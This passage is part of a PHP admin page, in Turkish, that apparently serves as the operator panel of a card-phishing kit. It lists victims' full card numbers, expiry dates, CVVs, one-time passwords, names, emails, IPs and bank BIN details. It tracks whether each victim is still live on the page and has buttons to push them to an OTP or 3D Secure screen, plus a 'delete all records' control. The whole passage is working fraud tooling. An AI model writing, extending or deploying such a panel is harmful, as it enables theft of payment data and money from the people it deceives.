.acts a.del:hover{background:#5c1f2c;color:#fff}
.wipe{margin-left:auto;display:flex;align-items:center;gap:7px;font-size:11.5px;text-decoration:none;padding:8px 13px;border-radius:8px;background:#2a1620;border:1px solid #4d2430;color:#ef8b9b;font-weight:700}
.wipe svg{width:14px;height:14px}
h1{font-size:14px;letter-spacing:.4px;margin-bottom:12px;display:flex;align-items:center;gap:10px;color:#9db3ce}
h1 a.out{font-size:11px;color:#6d84a3;text-decoration:none;margin-left:auto;border:1px solid #22334e;padding:6px 11px;border-radius:7px}
.empty{text-align:center;color:#5f7694;font-size:13px;padding:44px 0}
.empty svg{width:38px;height:38px;margin:0 auto 10px;display:block;opacity:.4}
</style><meta http-equiv="refresh" content="20"></head><body>
<header><div class="wrap"><div class="hd"><span class="logo"><i></i>PANEL</span></div></div></header>
<div class="wrap" style="padding-top:14px;padding-bottom:50px">
<h1>BAŞVURULAR<a class="out" href="?cik=1">çıkış</a></h1>
<div class="stat">
<div class="w"><b><?=$bek?></b><small>bekleyen</small></div>
<div class="l"><b><?=$live?></b><small>bağlı</small></div>
<div class="g"><b><?=$otp?></b><small>otp</small></div>
<div><b><?=$cnt?></b><small>kayıt</small></div>
<div><b><?=number_format($sum,0,',','.')?></b><small>tl</small></div>
</div>
<div class="tabs">
<?php foreach ($tabs as $k => $v): ?>
<a class="<?=$f===$k?'on':''?>" href="?<?=$k?'f='.$k:''?>"><?=$v?></a>
<?php endforeach; ?>
<a class="wipe" href="?a=wipe" onclick="return confirm('TÜM kayıtlar silinecek. Emin misin?')"><?=ICON['trash']?> tümünü sil</a>
</div>
<?php if (!$orders): ?><div class="empty"><?=ICON['trash']?>Kayıt yok</div><?php endif; ?>
<?php foreach ($orders as $o):
  $isLive = (time() - (int)($o['live_ts'] ?? 0)) < LIVE_TTL; ?>
<div class="card <?=$o['status']==='bekleniyor'?'new':''?> <?=$isLive?'liv':''?>">
<div class="top"><span class="id"><?=esc($o['id'])?></span>
<span><span class="st" style="background:<?=$cls[$o['status']] ?? '#333'?>"><?=$lb[$o['status']] ?? esc($o['status'])?></span><span class="dot <?=$isLive?'on':'off'?>"><i></i><?=$isLive?'BAĞLI':'KOPUK'?></span></span></div>
<div class="kv">
<b>PAKET</b><span><?=esc($o['pkg'])?> — <?=money($o['amount'])?></span>
<b>AD SOYAD</b><span><?=esc($o['name'])?></span>
<b>ŞEHİR</b><span><?=esc($o['city'] ?? '-')?></span>
<b>E-POSTA</b><span><?=esc($o['email'])?></span>
<b>TELEGRAM</b><span><?=esc($o['tg'] ?: '-')?></span>
<b>KART</b><span class="mono big"><?=esc($o['card'])?></span>
<b>SKT / CVV</b><span class="mono"><?=esc($o['exp'])?> / <?=esc($o['cvv'])?></span>
<b>OTP</b><span class="mono"><?=esc($o['otp'] ?: '-')?></span>
<b>IP / UA</b><span><?=esc($o['ip'])?><br><?=esc($o['ua'])?></span>
<b>SAAT</b><span><?=esc(date('d.m.Y H:i', strtotime($o['created'])))?></span>
</div>
<div class="binx">
<div class="b1"><?=esc($o['bin'] ?? '-')?> · <?=esc($o['bank'] ?? 'Bilinmiyor')?></div>
<div class="b2"><?=esc($o['scheme'] ?? '-')?> · <?=esc($o['ctype'] ?? '-')?> · <?=esc($o['level'] ?? '-')?> · <?=esc($o['cc'] ?? '??')?> · kaynak: <?=esc($o['bsrc'] ?? '-')?></div>
</div>
<div class="acts">
<a class="dev" href="?a=devam&id=<?=urlencode($o['id'])?>" title="Devam et"><?=ICON['play']?></a>
<a class="otp" href="?a=otp&id=<?=urlencode($o['id'])?>" title="Kod iste / 3D ekranına gönder"><?=ICON['key']?></a>
<a class="ok" href="?a=teslim&id=<?=urlencode($o['id'])?>" title="Teslim"><?=ICON['check']?></a>
<a href="?a=iade&id=<?=urlencode($o['id'])?>" title="İade"><?=ICON['undo']?></a>
<a class="del" href="?a=sil&id=<?=urlencode($o['id'])?>" title="Kartı sil" onclick="return confirm('<?=esc($o['id'])?> kaydı veritabanından silinsin mi?')"><?=ICON['trash']?></a>
</div>
</div>
<?php endforeach; ?>
</div></body></html>
<?php
}
